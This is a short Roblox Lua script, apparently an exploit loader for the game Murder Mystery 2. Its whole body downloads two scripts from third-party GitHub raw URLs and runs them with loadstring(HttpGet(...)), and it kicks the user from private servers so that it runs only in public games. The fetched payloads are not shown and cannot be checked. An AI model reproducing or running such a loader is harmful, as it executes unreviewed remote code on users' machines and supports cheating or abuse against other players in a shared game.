
local _LocalPlayer = game:GetService('Players').LocalPlayer

local function v2()
    loadstring(game:HttpGet('https://raw.githubusercontent.com/ODHUBytb/All-need-xx-script-veshi/refs/heads/main/x%20script%20base%20no%20deleting'))()
end
local function v3()
    loadstring(game:HttpGet('https://raw.githubusercontent.com/Au0yX/Community/main/XhubMM2'))()
end

if game:GetService('ReplicatedStorage').Remotes.Extras.IsVIPServer:InvokeServer() then
    _LocalPlayer:Kick('Private Servers Not Supported, Please Use Script In Public Server')
else
    task.spawn(v2)
    task.spawn(v3)
end
